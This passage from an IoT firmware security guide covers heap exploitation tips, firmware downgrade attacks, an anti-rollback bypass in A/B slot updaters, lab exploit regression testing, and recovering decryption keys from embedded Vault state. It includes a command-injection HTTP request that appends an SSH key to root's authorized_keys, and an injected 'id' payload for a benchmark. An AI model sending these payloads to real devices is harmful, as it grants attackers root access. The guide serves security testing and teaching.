- **Fastbins + consolidation:** uClibc uses fastbins similar to glibc. A later large allocation can trigger `__malloc_consolidate()`, so any fake chunk must survive checks (sane size, `fd = 0`, and surrounding chunks seen as "in use").<sup>[[6]](#references)</sup>
- **Non-PIE binaries under ASLR:** if ASLR is enabled but the main binary is **non-PIE**, in-binary `.data/.bss` addresses are stable. You can target a region that already resembles a valid heap chunk header to land a fastbin allocation on a **function pointer table**.
- **Parser-stopping NUL:** when JSON is parsed, a `\x00` in the payload can stop parsing while keeping trailing attacker-controlled bytes for a stack pivot/ROP chain.
- **Shellcode via `/proc/self/mem`:** a ROP chain that calls `open("/proc/self/mem")`, `lseek()`, and `write()` can plant executable shellcode in a known mapping and jump to it.

## Prepared Operating Systems for Firmware Analysis

Operating systems like [AttifyOS](https://github.com/adi0x90/attifyos) and [EmbedOS](https://github.com/scriptingxss/EmbedOS) provide pre-configured environments for firmware security testing, equipped with necessary tools.

## Prepared OSs to analyze Firmware

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS is a distro intended to help you perform security assessment and penetration testing of Internet of Things (IoT) devices. It saves you a lot of time by providing a pre-configured environment with all the necessary tools loaded.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): Embedded security testing operating system based on Ubuntu 18.04 preloaded with firmware security testing tools.

## Firmware Downgrade Attacks & Insecure Update Mechanisms

Even when a vendor implements cryptographic signature checks for firmware images, **version rollback (downgrade) protection is frequently omitted**. When the boot- or recovery-loader only verifies the signature with an embedded public key but does not compare the *version* (or a monotonic counter) of the image being flashed, an attacker can legitimately install an **older, vulnerable firmware that still bears a valid signature** and thus re-introduce patched vulnerabilities.<sup>[[4]](#references)</sup>

Typical attack workflow:

1. **Obtain an older signed image**
   * Grab it from the vendor’s public download portal, CDN or support site.
   * Extract it from companion mobile/desktop applications (e.g. inside an Android APK under `assets/firmware/`).
   * Retrieve it from third-party repositories such as VirusTotal, Internet archives, forums, etc.
2. **Upload or serve the image to the device** via any exposed update channel:
   * Web UI, mobile-app API, USB, TFTP, MQTT, etc.
   * Many consumer IoT devices expose *unauthenticated* HTTP(S) endpoints that accept Base64-encoded firmware blobs, decode them server-side and trigger recovery/upgrade.
3. After the downgrade, exploit a vulnerability that was patched in the newer release (for example a command-injection filter that was added later).
4. Optionally flash the latest image back or disable updates to avoid detection once persistence is gained.

### Example: Command Injection After Downgrade

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

In the vulnerable (downgraded) firmware, the `md5` parameter is concatenated directly into a shell command without sanitisation, allowing injection of arbitrary commands (here – enabling SSH key-based root access). Later firmware versions introduced a basic character filter, but the absence of downgrade protection renders the fix moot.<sup>[[4]](#references)</sup>

### Extracting Firmware From Mobile Apps

Many vendors bundle full firmware images inside their companion mobile applications so that the app can update the device over Bluetooth/Wi-Fi. These packages are commonly stored unencrypted in the APK/APEX under paths like `assets/fw/` or `res/raw/`. Tools such as `apktool`, `ghidra`, or even plain `unzip` allow you to pull signed images without touching the physical hardware.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### Updater-only anti-rollback bypass in A/B slot designs

Some vendors do implement an anti-downgrade **ratchet**, but only inside the *updater* logic (for example a UDS routine over CAN, a recovery command, or a userspace OTA agent). If the **bootloader** later checks only the image signature/CRC and trusts the partition table or slot metadata, rollback protection can still be bypassed.<sup>[[7]](#references)</sup>

Typical weak design:

- Firmware metadata contains both a version descriptor and a **security ratchet** / monotonic counter.
- The updater compares the image ratchet against a value stored in persistent storage and rejects older signed images.
- The bootloader does **not** parse that ratchet and only verifies header, CRC, and signature before booting the selected slot.
- Slot activation is stored separately in a partition table or per-slot generation counter and is **not cryptographically bound** to the exact firmware digest that was validated.

This creates a **validate-one-image / boot-another-image** primitive in dual-slot systems. If the attacker can make the updater mark slot B as the next boot target using a current signed image, and can later overwrite slot B before reboot, the bootloader may still boot the downgraded image because it only trusts the already-committed slot metadata.

Common abuse pattern:

1. Upload a **current signed** firmware into the passive slot and run the normal validation/switch routine so the layout marks that slot as next active.
2. **Do not reboot yet**. Re-enter the slot-preparation/erase routine in the same session.
3. Abuse stale boot-state or stale slot-selection logic so the updater erases the **same physical slot** that was just promoted.
4. Write an **older but still signed** firmware into that slot.
5. Skip the validation routine that enforces the ratchet and reboot directly.
6. The bootloader selects the promoted slot, verifies only signature/integrity, and boots the old image.

Things to look for when reversing A/B update implementations:

- Slot selection derived from **boot-time flags** that are not refreshed after a successful switch.
- A `prepare_passive_slot()`-style routine that erases a slot based on stale state instead of the **current committed layout**.
- A `part_write_layout()`-style function that only bumps a **generation counter** / active flag and does not store the validated image hash.
- Ratchet checks implemented in userspace or updater code, but **not** in ROM / bootloader / secure boot stages.
- Erase or recovery routines that leave the slot marked as bootable even after its content was removed and rewritten.

### Checklist for Assessing Update Logic

* Is the transport/authentication of the *update endpoint* adequately protected (TLS + authentication)?
* Does the device compare **version numbers** or a **monotonic anti-rollback counter** before flashing?
* Is the image verified inside a secure boot chain (e.g. signatures checked by ROM code)?
* Does the **bootloader enforce the same ratchet** as the updater, instead of only checking signature/CRC?
* Is slot activation metadata **bound to the validated firmware digest/version**, or can a slot be modified after promotion?
* After a slot switch succeeds, is the device forced to reboot or are later update/erase routines still reachable in the same session?
* Does userland code perform additional sanity checks (e.g. allowed partition map, model number)?
* Are *partial* or *backup* update flows reusing the same validation logic?

> 💡  If any of the above are missing, the platform is probably vulnerable to rollback attacks.

## Vulnerable firmware to practice

To practice discovering vulnerabilities in firmware, use the following vulnerable firmware projects as a starting point.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- The Damn Vulnerable Router Firmware Project
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Damn Vulnerable ARM Router (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria Labs VM 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Damn Vulnerable IoT Device (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### Compare a vulnerable IoT image with its corrected twin

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) provides synthetic Yocto `qemuarm64` images with one device profile and one weakness per image, plus corrected twins for comparison.<sup>[[16]](#references)</sup> These are lab images, **not vendor firmware**: some radio-derived cases carry application frames over MQTT or TCP rather than emulating the radio.<sup>[[17]](#references)</sup> Run them only in an isolated, disposable environment; do not expose forwarded ports to untrusted networks.<sup>[[16]](#references)</sup>

To regression-test an exploit, build one image and its `-fixed` twin, boot them **one at a time**, and send the same input to each.<sup>[[17]](#references)[[18]](#references)</sup> The fixed twin keeps the device and service but removes the targeted weakness.<sup>[[18]](#references)</sup> `--only-fixed` selects only corrected images, and `--firmware` limits the build to an exact ID.<sup>[[19]](#references)</sup> Docker Compose builds the Yocto image; host boot needs QEMU and `zstd`, or `scripts/run-qemu-docker.sh` on a Linux Docker host.<sup>[[16]](#references)</sup>

For example, from the benchmark repository root, compare the smart-plug MQTT maintenance [command-injection](../../pentesting-web/command-injection.md) case.<sup>[[17]](#references)</sup> Boot the vulnerable image in one terminal, then run the client in another; stop QEMU before booting the fixed image and repeat the same client request.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> The client uses the host-forwarded MQTT port `1883`; the vulnerable response includes `uid=0(root)`, whereas the fixed image should not execute the injected `id`.<sup>[[17]](#references)[[18]](#references)</sup> This tests the exploit signal, not just a static finding.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

For other image IDs and protocol-specific test clients, use the benchmark's device payload guide. Its synthetic PLC case forwards guest Modbus/TCP `502` to host `1502`; the [Modbus](../../network-services-pentesting/pentesting-modbus.md) and [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) pages cover the underlying protocols.<sup>[[17]](#references)</sup>

## Recovering firmware decryption keys from embedded KMS/Vault state

When an update image mixes small plaintext metadata with a large high-entropy blob, do container triage before brute-forcing anything:<sup>[[1]](#references)</sup>

- Dump headers, offsets and line boundaries with `hexdump`, `xxd`, `strings -tx`, `base64 -d`, and `binwalk -E`.
- `Salted__` usually means OpenSSL `enc` format: the next 8 bytes are the salt and the remaining bytes are ciphertext.
- A Base64 field that decodes to exactly `256` bytes is a strong hint that you are looking at an RSA-2048 ciphertext wrapping a random firmware password/session key.
- Detached PGP material in the same file often protects authenticity only; do not assume it is the confidentiality mechanism.

If static key hunting (`grep`, `strings`, PEM/PGP searches) fails, reverse the **operational decrypt path** instead of only searching for private keys:

- Decompile the updater / management binary and trace who reads the encrypted blob, which helper/API unwraps it, and the logical key name it requests.
- Search the extracted root filesystem for KMS state (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`) plus unit files and init scripts.
- Treat plaintext `vault operator unseal ...`, recovery keys, bootstrap tokens, or local KMS auto-unseal scripts as equivalent to private-key material.

If the appliance ships the original Vault binary and storage backend, replaying that environment is usually easier than reimplementing Vault internals:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

With root on the cloned KMS:

- Make transit keys exportable only inside the isolated clone: `vault write transit/keys/<name>/config exportable=true`
- Export the unwrap key: `vault read transit/export/encryption-key/<name>`
- Try the recovered RSA key with the exact padding/hash pair used by the KMS. A failed PKCS#1 v1.5 decrypt and a failed default OAEP decrypt do **not** prove the key is wrong; many Vault-backed flows use OAEP with SHA-256, while common libraries default to SHA-1.
- If the payload starts with `Salted__`, reproduce the vendor's OpenSSL KDF exactly (`EVP_BytesToKey`, often MD5 on legacy appliances) before attempting AES-CBC decryption.

This turns "encrypted firmware" into a more general problem: **recover the appliance-side operational keys, then reproduce the exact unwrap + KDF parameters offline**.

## Training and Certifications

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## References

- [1] [Cracking Firmware with Claude: Senior-Level Skill, Junior-Level Autonomy](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Firmware Security Testing Methodology](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Practical IoT Hacking: The Definitive Guide to Attacking the Internet of Things](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Exploiting zero days in abandoned hardware – Trail of Bits blog](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [How a $20 Smart Device Gave Me Access to Your Home](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Now You See mi: Now You're Pwned](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Exploiting the Tesla Wall Connector from its charge port connector - Part 2: bypassing the anti-downgrade](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Make it Blink: Over-the-Air Exploitation of the Philips Hue Bridge](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS on QEMU Part 1: Unpacking](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Linux kernel documentation - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS on QEMU Part 2: Debugging and Fixing](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Dell BIOS Passwords: Weak XOR Encryption Allows Recovery from SPI Flash (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Dell BIOS password recovery tooling](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Brushing Up on Hardware Hacking Part 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [How And Why We Hacked Cypherock Hardware Wallet: The Full Story](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [IoTPwnBench README](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench native device scenarios and payloads](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench corrected twins and firmware-building guide](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench build selector script](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Hacking the My Arcade Contra Pocket Player - Part II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
